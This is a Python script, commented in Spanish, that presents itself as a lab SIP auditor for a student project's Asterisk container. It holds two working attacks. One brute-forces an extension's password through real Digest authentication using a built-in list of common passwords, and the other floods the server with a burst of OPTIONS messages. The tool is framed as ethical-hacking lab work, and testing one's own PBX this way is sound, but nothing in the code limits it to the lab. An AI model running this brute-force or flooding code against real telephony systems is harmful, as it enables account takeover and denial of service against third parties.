#!/usr/bin/env python3
"""
OpenPulse AI - Auditor SIP de laboratorio (hacking etico).

USO EXCLUSIVO contra la central propia del laboratorio (contenedor "asterisk" en la red Docker del
proyecto). Prohibido usarlo contra la red de la PUCP o contra sistemas de terceros.

Modos:
  fuerza-bruta : prueba una lista de claves contra una extension usando autenticacion Digest real
                 (REGISTER -> 401 -> REGISTER con respuesta MD5). Si una clave funciona, la cuenta
                 quedaria comprometida: el script lo reporta y borra el registro (Expires: 0).
  inundacion   : envia una rafaga de mensajes OPTIONS y cuenta cuantas respuestas devuelve la central.

Todo lo que imprime es lo que realmente respondio el servidor (o el silencio, si el firewall lo bloqueo).
"""
import argparse
import hashlib
import json
import random
import re
import socket
import string
import time

def claves_defecto(ext: str) -> list:
    """Diccionario corto: claves comunes + el patron "Clave<ext>!" (un atacante prueba patrones obvios)."""
    return ["123456", ext, "password", "admin", "asterisk", "openpulse", "Clave2025!", f"Clave{ext}!", "qwerty", "1234"]


def aleatorio(n=10):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def md5(t: str) -> str:
    return hashlib.md5(t.encode()).hexdigest()


class Cliente:
    def __init__(self, objetivo: str, puerto: int, dominio: str, espera: float, origen: str = ""):
        self.destino = (socket.gethostbyname(objetivo), puerto)
        self.dominio = dominio or self.destino[0]
        self.s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        if origen:
            self.s.bind((origen, 0))
        self.s.connect(self.destino)
        self.ip, self.puerto = self.s.getsockname()
        self.s.settimeout(espera)

    def register(self, ext: str, cseq: int, callid: str, tag: str, expires: int = 60, auth: str = "") -> str:
        msg = (
            f"REGISTER sip:{self.dominio} SIP/2.0\r\n"
            f"Via: SIP/2.0/UDP {self.ip}:{self.puerto};branch=z9hG4bK{aleatorio()};rport\r\n"
            f"Max-Forwards: 70\r\n"
            f"From: <sip:{ext}@{self.dominio}>;tag={tag}\r\n"
            f"To: <sip:{ext}@{self.dominio}>\r\n"
            f"Call-ID: {callid}\r\n"
            f"CSeq: {cseq} REGISTER\r\n"
            f"Contact: <sip:{ext}@{self.ip}:{self.puerto}>\r\n"
            f"Expires: {expires}\r\n"
            + (f"Authorization: {auth}\r\n" if auth else "")
            + "User-Agent: OpenPulse-Auditor-Lab\r\nContent-Length: 0\r\n\r\n"
        )
        self.s.send(msg.encode())
        return self.recibir(cseq)

    def recibir(self, cseq: int) -> str:
        """Devuelve la respuesta final para ese CSeq (ignora 100 Trying); '' si no hubo respuesta."""
        fin = time.time() + self.s.gettimeout()
        while time.time() < fin:
            try:
                datos = self.s.recv(65535).decode(errors="replace")
            except (socket.timeout, ConnectionRefusedError):
                return ""
            if f"CSeq: {cseq} " in datos and not datos.startswith("SIP/2.0 100"):
                return datos
        return ""


def digest(resp401: str, ext: str, clave: str, dominio: str) -> str:
    cab = re.search(r"^WWW-Authenticate:\s*Digest\s+(.*)$", resp401, re.M | re.I)
    p = dict(re.findall(r'(\w+)="?([^",]+)"?', cab.group(1)))
    uri = f"sip:{dominio}"
    ha1 = md5(f"{ext}:{p['realm']}:{clave}")
    ha2 = md5(f"REGISTER:{uri}")
    campos = [f'username="{ext}"', f'realm="{p["realm"]}"', f'nonce="{p["nonce"]}"', f'uri="{uri}"', "algorithm=MD5"]
    if "auth" in p.get("qop", ""):
        cnonce, nc = aleatorio(16), "00000001"
        resp = md5(f"{ha1}:{p['nonce']}:{nc}:{cnonce}:auth:{ha2}")
        campos += [f'response="{resp}"', "qop=auth", f"nc={nc}", f'cnonce="{cnonce}"']
    else:
        campos.append(f'response="{md5(f"{ha1}:{p["nonce"]}:{ha2}")}"')
    if "opaque" in p:
        campos.append(f'opaque="{p["opaque"]}"')
    return "Digest " + ", ".join(campos)


def codigo(resp: str) -> str:
    return resp.split("\r\n", 1)[0].replace("SIP/2.0 ", "") if resp else "SIN RESPUESTA (bloqueado o caido)"


def fuerza_bruta(a) -> dict:
    c = Cliente(a.objetivo, a.puerto, a.dominio, a.espera, a.origen)
    claves = a.claves.split(",") if a.claves else claves_defecto(a.ext)
    print(f"[auditor] IP del atacante de laboratorio: {c.ip}  ->  objetivo {c.destino[0]}:{c.destino[1]}  ext. {a.ext}")
    intentos, silencios, comprometida = [], 0, None
    for i, clave in enumerate(claves, 1):
        callid, tag = aleatorio(16), aleatorio(8)
        r1 = c.register(a.ext, 1, callid, tag)
        if not r1:
            resultado = codigo("")
        elif " 401 " in r1.split("\r\n", 1)[0] + " ":
            r2 = c.register(a.ext, 2, callid, tag, auth=digest(r1, a.ext, clave, c.dominio))
            resultado = codigo(r2)
            if r2.startswith("SIP/2.0 200"):
                comprometida = clave
                c.register(a.ext, 3, callid, tag, expires=0, auth=digest(r1, a.ext, clave, c.dominio))  # limpiar el registro
        else:
            resultado = codigo(r1)
        oculta = clave[:2] + "*" * (len(clave) - 2)
        print(f"  intento {i:2d}  clave {oculta:<12} -> {resultado}")
        intentos.append({"intento": i, "resultado": resultado})
        if comprometida:
            print(f"[auditor] CUENTA COMPROMETIDA: la clave de la ext. {a.ext} estaba en el diccionario. Registro eliminado.")
            break
        silencios = silencios + 1 if not r1 else 0
        if silencios >= 3:
            print("[auditor] El servidor dejo de responder a esta IP: el ataque fue BLOQUEADO.")
            break
        time.sleep(a.pausa)
    return {"modo": "fuerza-bruta", "ip_atacante": c.ip, "intentos": len(intentos),
            "comprometida": bool(comprometida), "bloqueado": silencios >= 3}


def inundacion(a) -> dict:
    c = Cliente(a.objetivo, a.puerto, a.dominio, 0.2, a.origen)
    print(f"[auditor] IP del atacante de laboratorio: {c.ip}  ->  rafaga de {a.n} OPTIONS a {c.destino[0]}:{c.destino[1]}")
    t0 = time.time()
    for i in range(a.n):
        msg = (f"OPTIONS sip:{c.dominio} SIP/2.0\r\nVia: SIP/2.0/UDP {c.ip}:{c.puerto};branch=z9hG4bK{aleatorio()};rport\r\n"
               f"Max-Forwards: 70\r\nFrom: <sip:{a.ext}@{c.dominio}>;tag={aleatorio(6)}\r\nTo: <sip:{c.dominio}>\r\n"
               f"Call-ID: {aleatorio(16)}\r\nCSeq: {i + 1} OPTIONS\r\nContent-Length: 0\r\n\r\n")
        c.s.send(msg.encode())
    duracion = time.time() - t0
    respuestas, fin = 0, time.time() + 3
    while time.time() < fin:
        try:
            if c.s.recv(65535).startswith(b"SIP/2.0"):
                respuestas += 1
        except (socket.timeout, ConnectionRefusedError):
            pass
    print(f"[auditor] Enviados {a.n} mensajes en {duracion:.2f} s ({a.n / max(duracion, 1e-3):.0f} msg/s); respuestas recibidas: {respuestas}")
    return {"modo": "inundacion", "ip_atacante": c.ip, "enviados": a.n, "respuestas": respuestas}


if __name__ == "__main__":
    ap = argparse.ArgumentParser(description="Auditor SIP de laboratorio - solo para la central propia")
    ap.add_argument("modo", choices=["fuerza-bruta", "inundacion"])
    ap.add_argument("--objetivo", default="asterisk")
    ap.add_argument("--puerto", type=int, default=5060)
    ap.add_argument("--dominio", default="")
    ap.add_argument("--ext", default="9999", help="extension a auditar (por defecto, la senuelo 9999)")
    ap.add_argument("--claves", default="", help="lista separada por comas (por defecto, un diccionario corto)")
    ap.add_argument("--espera", type=float, default=2.0, help="segundos a esperar cada respuesta")
    ap.add_argument("--pausa", type=float, default=0.3)
    ap.add_argument("--n", type=int, default=300)
    ap.add_argument("--origen", default="", help="IP local de origen (opcional)")
    a = ap.parse_args()
    res = fuerza_bruta(a) if a.modo == "fuerza-bruta" else inundacion(a)
    print("RESULTADO " + json.dumps(res))
